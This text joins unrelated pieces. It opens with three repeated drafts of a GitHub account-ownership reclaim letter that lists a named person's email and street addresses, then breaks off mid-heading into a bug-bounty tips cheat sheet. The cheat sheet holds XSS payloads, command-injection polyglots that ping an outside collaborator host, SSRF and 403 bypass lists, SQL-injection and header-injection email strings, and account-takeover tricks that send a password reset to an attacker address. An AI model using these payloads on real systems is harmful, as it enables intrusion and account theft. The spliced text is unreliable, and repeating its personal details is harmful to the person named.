Subject: Formal Account & Repository Ownership Reclaim Request — @re1Lucky365, @adpsnake7-beep, @adpbetty

Date: December 23, 2026

From (Owner / Principal Authority):
Robert Edward Evans
Primary Contact Email(s): evansrobert517@gmail.com | [Alternate Verified Email: evansrobert1496@...]
Phone: [Current Phone Number]
Mailing Address: [Current Mailing Address]
Prior Associated Addresses (if requested for identity corroboration):
  • 1800 North 100 West, Washington, Indiana 47501
  • 614 North Meridian Street, Washington, Indiana 47501

To:
GitHub Support / Trust & Safety / Account Recovery Team
https://support.github.com/

------------------------------------------------------------------------
1. ACCOUNTS SUBJECT TO OWNERSHIP VERIFICATION & RECLAIM
------------------------------------------------------------------------
I, Robert Edward Evans, am the sole creator, owner, and principal authority for the following GitHub accounts:

  1. @re1Lucky365
  2. @adpsnake7-beep
  3. @adpbetty

I am requesting assistance with verifying my ownership, securing account access, and confirming administrative/ownership continuity over the accounts and repositories listed below.

------------------------------------------------------------------------
2. CORE REPOSITORIES COVERED
------------------------------------------------------------------------
  • adpbetty-one-way-vault (formerly one-way-in / no-way-out)
  • sovereign-global-law-hub
  • Brandy-lynn-snyder-studio
  • re1Lucky365/Versatile-Ui
  • re1Lucky365/raspberry-deploy-template
      - Known verified PR/Commit reference: PR #1 ("Update README.md") merged
        from re1Lucky365-patch-1 into main on December 18, 2026
        (commit aed6640, merge commit d6c08e3)
  • re1Lucky365/ldaputils (fork of stonezdj/ldaputils)
  • [Optional additional repositories: ghidra-mcp-pipeline, global-recovery-roadmap, gag-order-defense]

Licensing Standard: Dual-licensed under the MIT License and the Apache License, Version 2.0 (where applicable).

------------------------------------------------------------------------
3. CRYPTOGRAPHIC & TECHNICAL PROOF OF OWNERSHIP
------------------------------------------------------------------------
I retain local control of the cryptographic keys, signed commit history, and offline full-history Git bundles for these repositories. I can provide any of the following proofs upon request through your secure verification channel:

A. SSH Public Key(s) & Fingerprint(s):
   • Primary SSH Key Fingerprint (SHA256): [Paste output of `ssh-keygen -lf ~/.ssh/id_ed25519.pub`]
   • Secondary/Deploy Key Fingerprint (if applicable): [SHA256:...]
   • Account(s) Bound: @re1Lucky365, @adpsnake7-beep, @adpbetty

B. GPG Signing Key(s) & Fingerprint(s):
   • GPG Key ID / Long Format: [Paste output of `gpg --list-secret-keys --keyid-format=long`]
   • Full 40-char GPG Fingerprint: [XXXX XXXX XXXX XXXX XXXX  XXXX XXXX XXXX XXXX XXXX]
   • Signed Verification Challenge: Available immediately upon receipt of a GitHub-issued nonce/token.

C. Verified Commit SHAs & Signed Tag Proof:
   • re1Lucky365/raspberry-deploy-template: commit `aed6640`, merge commit `d6c08e3` (2026-12-18)
   • adpbetty-one-way-vault HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • sovereign-global-law-hub HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • Brandy-lynn-snyder-studio HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • re1Lucky365/Versatile-Ui HEAD SHA: [Paste output of `git rev-parse HEAD`]

D. Offline Git Bundle & SHA-256 Manifest Verification:
   • Tooling: Full-history Git bundles generated and verified offline (`git bundle verify`), sealed with SHA-256 checksum manifests and `PROVENANCE.json` records (via `scripts/bundle_and_mirror.sh` and `scripts/verify_bundle.sh`).
   • Bundle Filename(s) & SHA-256 Digest(s):
     - [repo-name.bundle]: [SHA-256 hex digest]
   • Pre-bundle secret scanning and SAST enforced locally using Gitleaks, Betterleaks, and Semgrep.

E. Authored Governance & Security Policies (December 17, 2026):
   • Cryptographic Key Hierarchy & Custody Policy
   • Access Control & Security Governance Policy
   • Offline isolation standards (PrivateNetwork=yes, network_mode: none, chmod a-w)

------------------------------------------------------------------------
4. REQUESTED ACTIONS
------------------------------------------------------------------------
1. Confirm receipt of this ownership verification and reclaim request and provide a Support Ticket ID.
2. Initiate your secure identity and cryptographic challenge process (SSH/GPG signature verification or email verification) for @re1Lucky365, @adpsnake7-beep, and @adpbetty.
3. Restore/confirm primary owner access and enable or verify account hardening (2FA, branch protection rules, signed commit enforcement, and unauthorized session revocation).
4. Notify me in writing at evansrobert517@gmail.com of any additional documentation or signed challenge output required to complete verification.

Sincerely,

________________________________________
Robert Edward Evans
Principal Authority / Repository Owner
@re1Lucky365 | @adpsnake7-beep | @adpbetty
ssh-keygen -lf ~/.ssh/id_ed25519.pub
gpg --list-secret-keys --keyid-format=long
for r in adpbetty-one-way-vault sovereign-global-law-hub Brandy-lynn-snyder-studio Versatile-Ui raspberry-deploy-template ldaputils; do
  [ -d "$r/.git" ] && echo "$r: $(git -C "$r" rev-parse HEAD)"
done
#!/usr/bin/env bash
set -euo pipefail

REPOS=(
  "adpbetty-one-way-vault"
  "sovereign-global-law-hub"
  "Brandy-lynn-snyder-studio"
  "Versatile-Ui"
  "raspberry-deploy-template"
  "ldaputils"
)

for repo in "${REPOS[@]}"; do
  if [[ -d "$repo/.git" ]]; then
    echo "=== $repo ==="
    git -C "$repo" remote -v
    git -C "$repo" status -sb
    git -C "$repo" log -n 1 --show-signature || true
    echo
  fi
done
Subject: Formal Account & Repository Ownership Reclaim Request — @re1Lucky365, @adpsnake7-beep, @adpbetty

Date: December 23, 2026

From (Owner / Principal Authority):
Robert Edward Evans
Primary Contact Email(s): evansrobert517@gmail.com | [Alternate Verified Email: evansrobert1496@...]
Phone: [Current Phone Number]
Mailing Address: [Current Mailing Address]
Prior Associated Addresses (if requested for identity corroboration):
  • 1800 North 100 West, Washington, Indiana 47501
  • 614 North Meridian Street, Washington, Indiana 47501

To:
GitHub Support / Trust & Safety / Account Recovery Team
https://support.github.com/

------------------------------------------------------------------------
1. ACCOUNTS SUBJECT TO OWNERSHIP VERIFICATION & RECLAIM
------------------------------------------------------------------------
I, Robert Edward Evans, am the sole creator, owner, and principal authority for the following GitHub accounts:

  1. @re1Lucky365
  2. @adpsnake7-beep
  3. @adpbetty

I am requesting assistance with verifying my ownership, securing account access, and confirming administrative/ownership continuity over the accounts and repositories listed below.

------------------------------------------------------------------------
2. CORE REPOSITORIES COVERED
------------------------------------------------------------------------
  • adpbetty-one-way-vault (formerly one-way-in / no-way-out)
      - Architecture: Deterministic, offline high-horizon forward modeling
        and global data monitoring pipeline (jump-ahead state projection,
        immutable SHA-256 hash chains, invariant policy gates, and tiered
        SQLite + ZFS rollup storage)
  • sovereign-global-law-hub
  • Brandy-lynn-snyder-studio
  • re1Lucky365/Versatile-Ui
  • re1Lucky365/raspberry-deploy-template
      - Known verified PR/Commit reference: PR #1 ("Update README.md") merged
        from re1Lucky365-patch-1 into main on December 18, 2026
        (commit aed6640, merge commit d6c08e3)
  • re1Lucky365/ldaputils (fork of stonezdj/ldaputils)
  • [Optional additional repositories: ghidra-mcp-pipeline, global-recovery-roadmap, gag-order-defense]

Licensing Standard: Dual-licensed under the MIT License and the Apache License, Version 2.0 (where applicable).

------------------------------------------------------------------------
3. CRYPTOGRAPHIC & TECHNICAL PROOF OF OWNERSHIP
------------------------------------------------------------------------
I retain local control of the cryptographic keys, signed commit history, and offline full-history Git bundles for these repositories. I can provide any of the following proofs upon request through your secure verification channel:

A. SSH Public Key(s) & Fingerprint(s):
   • Primary SSH Key Fingerprint (SHA256): [Paste output of `ssh-keygen -lf ~/.ssh/id_ed25519.pub`]
   • Secondary/Deploy Key Fingerprint (if applicable): [SHA256:...]
   • Account(s) Bound: @re1Lucky365, @adpsnake7-beep, @adpbetty

B. GPG Signing Key(s) & Fingerprint(s):
   • GPG Key ID / Long Format: [Paste output of `gpg --list-secret-keys --keyid-format=long`]
   • Full 40-char GPG Fingerprint: [XXXX XXXX XXXX XXXX XXXX  XXXX XXXX XXXX XXXX XXXX]
   • Signed Verification Challenge: Available immediately upon receipt of a GitHub-issued nonce/token.

C. Verified Commit SHAs & Signed Tag Proof:
   • re1Lucky365/raspberry-deploy-template: commit `aed6640`, merge commit `d6c08e3` (2026-12-18)
   • adpbetty-one-way-vault HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • sovereign-global-law-hub HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • Brandy-lynn-snyder-studio HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • re1Lucky365/Versatile-Ui HEAD SHA: [Paste output of `git rev-parse HEAD`]

D. Offline Git Bundle & SHA-256 Manifest Verification:
   • Tooling: Full-history Git bundles generated and verified offline (`git bundle verify`), sealed with SHA-256 checksum manifests and `PROVENANCE.json` records (via `scripts/bundle_and_mirror.sh` and `scripts/verify_bundle.sh`).
   • Bundle Filename(s) & SHA-256 Digest(s):
     - [repo-name.bundle]: [SHA-256 hex digest]
   • Pre-bundle secret scanning and SAST enforced locally using Gitleaks, Betterleaks, and Semgrep.

E. Authored Governance & Security Policies (December 17, 2026):
   • Cryptographic Key Hierarchy & Custody Policy
   • Access Control & Security Governance Policy
   • Offline isolation standards (PrivateNetwork=yes, network_mode: none, chmod a-w)

F. adpBetty One-Way-In / No-Way-Out Monitoring Pipeline Architecture:
   • Jump-Ahead State Projection: Logarithmic/Markov matrix exponentiation
     by squaring (O(log k) transitions across arbitrarily large horizons
     such as 999 billion steps) executed strictly offline without linear
     step-by-step compute exhaustion.
   • Forward-Secure Hash Chaining: Every ingested batch (`adpbetty_seal.py`
     / `unified_diag_pipeline.py`) is chained with SHA-256 manifests and
     Merkle roots for tamper-evident offline verification.
   • Deterministic Boundary Invariants (`secpolicy-validate`): Strict Draft
     2020-12 JSON Schema enforcement, quarantine bundle policy gates, and
     local secret/SAST checks (Gitleaks, Betterleaks, Semgrep) prior to
     read-only archival (`chmod a-w`).
   • Multi-Horizon Rollup Storage: Immutable quarantine payloads paired with
     tiered SQLite rollups (1m → 1h → 1d → 1y) and ZFS/Restic snapshots.

------------------------------------------------------------------------
4. REQUESTED ACTIONS
------------------------------------------------------------------------
1. Confirm receipt of this ownership verification and reclaim request and provide a Support Ticket ID.
2. Initiate your secure identity and cryptographic challenge process (SSH/GPG signature verification or email verification) for @re1Lucky365, @adpsnake7-beep, and @adpbetty.
3. Restore/confirm primary owner access and enable or verify account hardening (2FA, branch protection rules, signed commit enforcement, and unauthorized session revocation).
4. Notify me in writing at evansrobert517@gmail.com of any additional documentation or signed challenge output required to complete verification.

Sincerely,

________________________________________
Robert Edward Evans
Principal Authority / Repository Owner
@re1Lucky365 | @adpsnake7-beep | @adpbetty
ssh-keygen -lf ~/.ssh/id_ed25519.pub
gpg --list-secret-keys --keyid-format=long
for r in adpbetty-one-way-vault sovereign-global-law-hub Brandy-lynn-snyder-studio Versatile-Ui raspberry-deploy-template ldaputils; do
  [ -d "$r/.git" ] && echo "$r: $(git -C "$r" rev-parse HEAD)"
done
#!/usr/bin/env bash
set -euo pipefail

REPOS=(
  "adpbetty-one-way-vault"
  "sovereign-global-law-hub"
  "Brandy-lynn-snyder-studio"
  "Versatile-Ui"
  "raspberry-deploy-template"
  "ldaputils"
)

for repo in "${REPOS[@]}"; do
  if [[ -d "$repo/.git" ]]; then
    echo "=== $repo ==="
    git -C "$repo" remote -v
    git -C "$repo" status -sb
    git -C "$repo" log -n 1 --show-signature || true
    echo
  fi
done
Subject: Formal Account & Repository Ownership Reclaim Request — @re1Lucky365, @adpsnake7-beep, @adpbetty

Date: December 23, 2026

From (Owner / Principal Authority):
Robert Edward Evans
Primary Contact Email(s): evansrobert517@gmail.com | [Alternate Verified Email: evansrobert1496@...]
Phone: [Current Phone Number]
Mailing Address: [Current Mailing Address]
Prior Associated Addresses (if requested for identity corroboration):
  • 1800 North 100 West, Washington, Indiana 47501
  • 614 North Meridian Street, Washington, Indiana 47501

To:
GitHub Support / Trust & Safety / Account Recovery Team
https://support.github.com/

------------------------------------------------------------------------
1. ACCOUNTS SUBJECT TO OWNERSHIP VERIFICATION & RECLAIM
------------------------------------------------------------------------
I, Robert Edward Evans, am the sole creator, owner, and principal authority for the following GitHub accounts:

  1. @re1Lucky365
  2. @adpsnake7-beep
  3. @adpbetty

I am requesting assistance with verifying my ownership, securing account access, and confirming administrative/ownership continuity over the accounts and repositories listed below.

------------------------------------------------------------------------
2. CORE REPOSITORIES COVERED
------------------------------------------------------------------------
  • adpbetty-one-way-vault (formerly one-way-in / no-way-out)
      - Architecture: Deterministic, offline high-horizon forward modeling
        and global data monitoring pipeline (45,000-step deterministic
        horizon simulation, O(log k) jump-ahead state projection across
        up to 999 billion steps, immutable SHA-256 hash chains, invariant
        policy gates, and tiered SQLite + ZFS rollup storage)
  • sovereign-global-law-hub
  • Brandy-lynn-snyder-studio
  • re1Lucky365/Versatile-Ui
  • re1Lucky365/raspberry-deploy-template
      - Known verified PR/Commit reference: PR #1 ("Update README.md") merged
        from re1Lucky365-patch-1 into main on December 18, 2026
        (commit aed6640, merge commit d6c08e3)
  • re1Lucky365/ldaputils (fork of stonezdj/ldaputils)
  • [Optional additional repositories: ghidra-mcp-pipeline, global-recovery-roadmap, gag-order-defense]

------------------------------------------------------------------------
3. IDENTITY, LEGAL OWNERSHIP RIGHTS & LICENSING
------------------------------------------------------------------------
A. Identity & Principal Authority:
   • Legal Owner / Principal Authority: Robert Edward Evans
   • Associated Handles: @re1Lucky365, @adpsnake7-beep, @adpbetty
   • Identity Corroboration: Available via primary email verification
     (evansrobert517@gmail.com), prior associated Indiana addresses listed
     above, and cryptographic challenge signing upon request.

B. Intellectual Property & Legal Ownership Rights:
   • All original source code, scripts, policies, documentation, schemas,
     and digital assets within the listed repositories are authored by
     and belong exclusively to Robert Edward Evans (except third-party
     upstream code explicitly attributed in forks such as
     re1Lucky365/ldaputils).
   • All rights regarding copyright, trademark, distribution, and
     attribution are reserved by the owner. Unauthorized cloning,
     impersonation, credential hijacking, or transfer of these accounts
     and repositories is strictly prohibited.
   • Supporting governance and enforcement artifacts include
     `DO-NOT-SELL.md`, `COPYRIGHT-ENFORCEMENT.md`, and
     `rights_enforcement_ledger.py` (SHA-256 hashed SQLite/JSONL logging).

C. Licensing Standard:
   • Dual-licensed under the MIT License and the Apache License, Version
     2.0 (where applicable).

------------------------------------------------------------------------
4. CRYPTOGRAPHIC & TECHNICAL PROOF OF OWNERSHIP
------------------------------------------------------------------------
I retain local control of the cryptographic keys, signed commit history, and offline full-history Git bundles for these repositories. I can provide any of the following proofs upon request through your secure verification channel:

A. SSH Public Key(s) & Fingerprint(s):
   • Primary SSH Key Fingerprint (SHA256): [Paste output of `ssh-keygen -lf ~/.ssh/id_ed25519.pub`]
   • Secondary/Deploy Key Fingerprint (if applicable): [SHA256:...]
   • Account(s) Bound: @re1Lucky365, @adpsnake7-beep, @adpbetty

B. GPG Signing Key(s) & Fingerprint(s):
   • GPG Key ID / Long Format: [Paste output of `gpg --list-secret-keys --keyid-format=long`]
   • Full 40-char GPG Fingerprint: [XXXX XXXX XXXX XXXX XXXX  XXXX XXXX XXXX XXXX XXXX]
   • Signed Verification Challenge: Available immediately upon receipt of a GitHub-issued nonce/token.

C. Verified Commit SHAs & Signed Tag Proof:
   • re1Lucky365/raspberry-deploy-template: commit `aed6640`, merge commit `d6c08e3` (2026-12-18)
   • adpbetty-one-way-vault HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • sovereign-global-law-hub HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • Brandy-lynn-snyder-studio HEAD SHA: [Paste output of `git rev-parse HEAD`]
   • re1Lucky365/Versatile-Ui HEAD SHA: [Paste output of `git rev-parse HEAD`]

D. Offline Git Bundle & SHA-256 Manifest Verification:
   • Tooling: Full-history Git bundles generated and verified offline
     (`git bundle verify`), sealed with SHA-256 checksum manifests and
     `PROVENANCE.json` records (via `scripts/bundle_and_mirror.sh` and
     `scripts/verify_bundle.sh`).
   • Bundle Filename(s) & SHA-256 Digest(s):
     - [repo-name.bundle]: [SHA-256 hex digest]

E. Authored Governance & Security Policies (December 17, 2026):
   • Cryptographic Key Hierarchy & Custody Policy
   • Access Control & Security Governance Policy
   • Offline isolation standards (PrivateNetwork=yes, network_mode: none, chmod a-w)

F. adpBetty One-Way-In / No-Way-Out Monitoring Pipeline Architecture:
   • 45,000-Step Deterministic Horizon & Jump-Ahead State Projection:
     - Direct linear simulation for 45,000-step deterministic transition
       checks where intermediate states or rule-drift auditing matter.
     - Logarithmic/Markov matrix exponentiation by squaring (O(log k)
       transitions across arbitrarily large horizons, including 999
       billion steps) executed strictly offline without linear compute
       exhaustion.
   • Forward-Secure Hash Chaining: Every ingested batch (`adpbetty_seal.py`
     / `unified_diag_pipeline.py`) is chained with SHA-256 manifests and
     Merkle roots for tamper-evident offline verification.
   • Deterministic Boundary Invariants (`secpolicy-validate`): Strict Draft
     2020-12 JSON Schema enforcement, quarantine bundle policy gates, and
     local secret/SAST checks (Gitleaks, Betterleaks, Semgrep) prior to
     read-only archival (`chmod a-w`).
   • Multi-Horizon Rollup Storage: Immutable quarantine payloads paired with
     tiered SQLite rollups (1m → 1h → 1d → 1y) and ZFS/Restic snapshots.

------------------------------------------------------------------------
5. ANTI-THEFT PREVENTIONS, KEYS, BADGES 
# BugBounty Tips	
Collection of `#bugbountytips` from twitter and my bash-jutsu.
# Recon
```
Google the company copyright footer to get more domains.
Use whoxy.com to perform reverse whois lookups with the email used to register the main domain/
Search for slide,docs,demos and video tutorials by your target. Manny innocent examples could leak juicy endpoints.
Use OpenSSL to get certificates. They can contain valuable info and common names form finding more subdomains.
Try to recreate data from deleted accounts by siging up with the old email address.
Check text version of HTML e-mail for template injections
When testing Rails Application add .json to url endpoints.
cat file | grep -Eo "(http|https)://[a-zA-Z0-9./?=_-]*"*
curl http://host.xx/file.js | grep -Eo "(http|https)://[a-zA-Z0-9./?=_-]*"* 
grep -EHirn "accesskey|admin|aes|api_key|apikey|checkClientTrusted|crypt|http:|https:|password|pinning|secret|SHA256|SharedPreferences|superuser|token|X509TrustManager|insert into|DB_USER|DB_PASSWORD" folder/
```

# Subdomain Enumeration
```
sublist3r -d $1 -o $1.txt
mkdir thirdlevel
echo "Gathering full third-level domain with sublister"
for domain in $(cat $1.txt); do sublist3r -d $domain -o thirdlevel/$domain.txt; cat thirdlevel/$domain.txt | sort -u >> final.txt; done 
echo "Probing for alive third-levels..."
cat final.txt | httprobe > probed.txt
```

# subdomain level extraction
|Regex pattern	|Domain level match|
| ------ | ------ |
|grep -P '^(?:[a-z0-9]+\.){1}[^.]*$'	|2nd level domains only|
|grep -P '^(?:[a-z0-9]+\.){2}[^.]*$'	|3rd level domains only|
|grep -P '^(?:[a-z0-9]+\.){2,}[^.]*$'	|3rd level domains or higher|
|grep -P '^(?:[a-z0-9]+\.){2,3}[^.]*$'	|3rd to 4th level domains only|
|grep -P '^(?:[a-z0-9]+\.){3,}[^.]*$'	|4th level domains or higher|

# Check live 
```
cat GREPABLENMAP.gnmap | grep 443/open | cut -d "(" -f 1 | cut -d : -f 2| tr -d " " | sed -E 's#https?://##I' | sed -E 's#/.*##' | sed -E 's#^\*\.?##' | sed -E 's#,#\n#g' | tr '[:upper:]' '[:lower:]' | uniq | sed -e 's/^/https:\/\//' | httpx -silent -timeout 2 -threads 100 -status-code -mc 200,302 |anew 
```
# Check live webapps from sublis3r
```
cat subdomains.txt | sed -E 's#https?://##I' | sed -E 's#/.*##' | sed -E 's#^\*\.?##' | sed -E 's#,#\n#g' | tr '[:upper:]' '[:lower:]' | uniq | sed -e 's/^/https:\/\//' | httpx -silent -timeout 2 -threads 100 -status-code -mc 200,302 |anew 
```
# Filter ffuf output
```
cat * | jq | grep "url\"" | grep -v "replayproxyurl" |grep -v "proxyurl"  | grep -v "FUZZ" | cut -d \" -f4
```

# Extract juicy data from js  
```
go install -v github.com/punishell/gofinder@v0.1.1
echo example.com | assetfinder | httprobe| subjs | gofinder

```

# Tools
```
Use exiftool to extract metadata from documents, it might reveal vulnerable htmltopdf generators
Use cloud_enum to find open google buckets or azure accounts 
Use Grep to extract endpoints with grep: grep -o -E '(https?://)?/?[{}a-z0-9A-Z_\.-]{2,}/[{}/a-z0-9A-Z_\.-]+'
Use WayBackmachine combined with paraminer or parameth
Passive parameter mining web.archive.org /cdx/search/cdx?url=*.target.com/*&output=text&fl=original&collapse=urlkey
Burp Collaborator alternative https://app.interactsh.com/#/
```

# Payloads
```
Inject payloads in parameter names, ?<script>alerty</script>=true
Use youtube(olx, etc...) videos with xss in names.
Use round brackets to inject payload into valid e-mail address.
X-Forwarded-For: ${payload}
Use longstring parameters for stacktrace.
WAFBYPASS ?page=";confirm`1`//   Rightwards -> 302; ?pag%65=";confirm`1`//   Rightwards -> 200 + XSS!
Redirect bypass %26next=http://example.com 
When testing nodejs site add %ff at the end of url https://target.com/%ff, most of times cause error and return stacktrace with full path
Add [] to name of parrameter: pwd= ->pwd[]=
when interacting with db try to put % in parameter  ?item=%
exiftool -Comment="\"><script>alert(prompt('XSS '))</script>" image.jpg
```

# Authentication & Autorization 
```
UUID Idor Trick, Register user with the same name, it maybe return uuid.
Try to bruteforce login endpoint. /login/${oauth_provider}, login/facebook, login/oauth/twitter login/oauth/v2/yahoo
403 Forbidden bypass, https://host.com/path =403, https://host.com/%2e/path = 200, 
Bypass paywalls by using Google Bot user agent.
User securitytrails.com to find the originating server IP
Do match and replace form false to true.
Set your birthday for today ot tomorrow to get discounts.
Skip steps: /step/shipping ->  ~~/step/payment~~ -> /step/confirm
Check does blackfriday coupon codes expires.
Use blind xss as password.
Login to site using Facebook and try tochange userid during POST requests
/api/v1/users/profile?id=MYID&id=ANOTHERUSERID -> HTTP 200 
```
# Email Restriction bypass
```
inti(;inti@inti.io;)@whitelisted.com

→ inti(;
→ inti@inti.io → my inbox!
→ ;)@whitelisted.com
● inti@inti.io(@whitelisted.com)
● inti+(@whitelisted.com;)@inti.io
```

# Email Address input fuzz
```
test+(<script>alert(1)</script>)@example.com
test@example(<script>alert(1)</script>).com
"<script>alert(1)</script>"@example.com

"<%=7*7%>"@example.com
test+(${{7*7}})@example.com

"'OR 1=1--"@example.com
"mail');DROP TABLE users;--"@example.com

test@example.burpcollaborator.net
test@[127.0.0.1]

victim&email=attacker@example.com

"%0d%0aContent-Lenght:%200@0d%0a%0d%0a"@example.com"recipient@test.com>\r\nRCPT TO:<victim+"@test.com
```
# Account takeover via Email 
```
GET /passwordreset

Double parameter (aka. HPP / HTTP parameter pollution):
email=victim@xyz.tld&email=hacker@xyz.tld
Carbon copy:
email=victim@xyz.tld%0a%0dcc:hacker@xyz.tld
Using separators:
email=victim@xyz.tld,hacker@xyz.tld
email=victim@xyz.tld%20hacker@xyz.tld
email=victim@xyz.tld|hacker@xyz.tld
No domain:
email=victim
No TLD (Top Level Domain):
email=victim@xyz
JSON table:
{"email":["victim@xyz.tld","hacker@xyz.tld"]}
```
# Password Reset:
```
reset userpassword: user@email.com.burpcolaborator.com
```
# Find GET parameters in example.com
```
assetfinder example.com | gau | egrep -v '(.css|.png|.jpeg|.jpg|.svg|.gif|.wolf)' | while read url; do vars=$(curl -s $url | grep -Eo "var [a-zA-Z0-9]+" | sed -e 's,'var','"$url"?',g' -e 's/ //g' | grep -v '.js' | sed 's/.*/&=xss/g'); echo -e "\e[1;33m$url\n\e[1;32m$vars"; done
```

# Command injection polyglot
```
/*$(ping -c 2 example.com)`ping -c 2 example.com``*/-ping -c 2 example.com-'/*$(ping -c 2 example.com)`ping -c 2 example.com` #*/-ping -c 2 example.com||'"||ping -c 2 example.com||"/*`*/
/*$(echo 1 >/tmp/rce1)`echo 1 >/tmp/rce1``*/-echo 1 >/tmp/rce1-'/*$(echo 1 >/tmp/rce1)`echo 1 >/tmp/rce1` #*/-echo 1 >/tmp/rce1||'"||echo 1 >/tmp/rce1||"/*`*/
|echo lol2137||a #' |echo lol2137||a #|" |echo lol2137||a #
||`ping -c 21 127.0.0.1` #' |ping -n 21 127.0.0.1||`ping -c 21 127.0.0.1` #\" |ping -n 21 127.0.0.1
||`ping -c 21 grb0fhwh3gg8b9g0nbeqddobp2vsjh.burpcollaborator.net` #' |ping -n 21 grb0fhwh3gg8b9g0nbeqddobp2vsjh.burpcollaborator.net||`ping -c 21 grb0fhwh3gg8b9g0nbeqddobp2vsjh.burpcollaborator.net` #\" |ping -n 21 grb0fhwh3gg8b9g0nbeqddobp2vsjh.burpcollaborator.net
||`dig grb0fhwh3gg8b9g0nbeqddobp2vsjh.burpcollaborator.net` #' |dig grb0fhwh3gg8b9g0nbeqddobp2vsjh.burpcollaborator.net||`dig grb0fhwh3gg8b9g0nbeqddobp2vsjh.burpcollaborator.net` #\" |dig grb0fhwh3gg8b9g0nbeqddobp2vsjh.burpcollaborator.net
$(sleep 21)
```
# SSRF Bypass list for localhost (127.0.0.1):
```
http://127.1/
http://0000::1:80/
http://[::]:80/
http://2130706433/
http://whitelisted@127.0.0.1
http://0x7f000001/
http://017700000001
http://0177.00.00.01
```

# Top 25 SSRF parameters
```
?dest={target}
?redirect={target}
?uri={target}
?path={target}
?continue={target}
?url={target}
?window={target}
?next={target}
?data={target}
?reference={target}
?site={target}
?html={target}
?val={target}
?validate={target}
?domain={target}
?callback={target}
?return={target}
?page={target}
?feed={target}
?host={target}
?port={target}
?to={target}
?out={target}
?view={target}
?dir={target}
```
# Top 25 RCE parameters
```
?cmd={payload}
?exec={payload}
?command={payload}
?execute{payload}
?ping={payload}
?query={payload}
?jump={payload}
?code={payload}
?reg={payload}
?do={payload}
?func={payload}
?arg={payload}
?option={payload}
?load={payload}
?process={payload}
?step={payload}
?read={payload}
?function={payload}
?req={payload}
?feature={payload}
?exe={payload}
?module={payload}
?payload={payload}
?run={payload}
?print={payload}
```
# Top 25 LFI parameters
```
?cat={payload}
?dir={payload}
?action={payload}
?board={payload}
?date={payload}
?detail={payload}
?file={payload}
?download={payload}
?path={payload}
?folder={payload}
?prefix={payload}
?include={payload}
?page={payload}
?inc={payload}
?locate={payload}
?show={payload}
?doc={payload}
?site={payload}
?type={payload}
?view={payload}
?content={payload}
?document={payload}
?layout={payload}
?mod={payload}
?conf={payload}
```

# HackerOne redirect parameters
```
/[redirect]
?targetOrigin=[redirect]
?fallback=[redirect]
?query=[redirect]
?redirection_url=[redirect]
?next=[redirect]
?ref_url=[redirect]
?state=[redirect]
?l=[redirect]
?redirect_uri=[redirect]
?forum_reg=[redirect]
?return_to=[redirect]
?redirect_url=[redirect]
?return_url=[redirect]
?host=[redirect]
?url=[redirect]
?redirectto=[redirect]
?return=[redirect]
?prejoin_data=[redirect]
?callback_url=[redirect]
?path=[redirect]
?authorize_callback=[redirect]
?email=[redirect]
?origin=[redirect]
?continue=[redirect]
?domain_name=[redirect]
?redir=[redirect]
?wp_http_referer=[redirect]
?endpoint=[redirect]
?shop=[redirect]
?qpt_question_url=[redirect]
?checkout_url=[redirect]
?ref_url=[redirect]
?redirect_to=[redirect]
?succUrl=[redirect]
?file=[redirect]
?link=[redirect]
?referrer=[redirect]
?recipient=[redirect]
?redirect=[redirect]
?u=[redirect]
?hostname=[redirect]
?returnTo=[redirect]
?return_path=[redirect]
?image=[redirect]
?requestTokenAndRedirect=[redirect]
?retURL=[redirect]
?next_url=[redirect]
```

# MORE PARAMETERS
https://github.com/1ndianl33t/Gf-Patterns

# Massive XSS
```
#!/bin/bash
# $1 => example.domain

subfinder -d $1 -o domains_subfinder_$1
amass enum --passive -d $1 -o domains_$1

cat domains_subfinder_$1 | tee -a domains_$1
cat domains_$1 | filter-resolved | tee -a domains_$1.txt

cat domains_$1.txt | ~/go/bin/httprobe -p http:81 -p http:8080 -p https:8443 | waybackurls | kxss | tee xss.txt
```
# Masive Top Parameters search
```
TBA 
echo "http://tesla.com" | waybackurls | httpx -silent -timeout 2 -threads 100 | gf redirect | anew
```
# Juicy GoogleDorks
```
site:example.com inurl:.cgi?
```
# File Upload and what to search
```
ASP / ASPX / PHP5 / PHP / PHP3: Webshell / RCE
SVG: Stored XSS / SSRF / XXE
GIF: Stored XSS / SSRF
CSV: CSV injection
XML: XXE
AVI: LFI / SSRF
HTML / JS : HTML injection / XSS / Open redirect
PNG / JPEG: Pixel flood attack (DoS)
ZIP: RCE via LFI / DoS
PDF / PPTX: SSRF / BLIND XXE
```
# File upload chain
```
../../../tmp/lol.png —> for path traversal
sleep(10)-- -.jpg —> for SQL injection
<svg onload=alert(document.domain)>.jpg/png —> for XSS
; sleep 10; —> for command injections
```
# Find JavaScript Files in Target.com
```
echo target.com | gau | grep '\.js$' | httpx -status-code -mc 200 -content-type | grep 'application/javascript'
or
cat domains | httpx -silent | subjs | anew
```
# Extract endpoints from \*.js 
```
cat file.js | grep -aoP "(?<=(\"|\'|\`))\/[a-zA-Z0-9_?&=\/\-\#\.]*(?=(\"|\'|\`))" | sort -u
```

# 403 bypass
```
https://target.com/admin/ –> HTTP 302 (redirect to login page)
https://target.com/admin..;/ –> HTTP 200 OK

https://target.com/../admin
https://target.com/whatever/..;/admin

site.com/secret –> HTTP 403 Forbidden
site.com/secret/ –> HTTP 200 OK
site.com/secret/. –> HTTP 200 OK
site.com//secret// –> HTTP 200 OK
site.com/./secret/.. –> HTTP 200 OK

X-Original-URL: /admin
X-Override-URL: /admin
X-Rewrite-URL: /admin

/accessible/..;/admin
/.;/admin
/admin;/
/admin/~
/./admin/./
/admin?param
/%2e/admin
/admin#

```
# Data leakage through .json
```
Here’s a tip to achieve sensitive data leak using .json extension.

Request:
GET /ResetPassword HTTP/1.1
{"email":"victim@example.com"}

Response:
HTTP/1.1 200 OK
Now let’s try this instead:

Request:
GET /ResetPassword.json HTTP/1.1
{"email":"victim@example.com"}

Response:
HTTP/1.1 200 OK
{"success":"true","token":"596a96-cc7bf-9108c-d896f-33c44a-edc8a"}
```
# Generate wordlist for target
```
echo "bugcrowd.com" | subfinder -silent | hakrawler -plain -usewayback -scope yolo | sed $'s/[./?=:&#]/\\n/g' | anew
```

# Check for SQLi
```
/?q=1
/?q=1'
/?q=1"
/?q=[1]
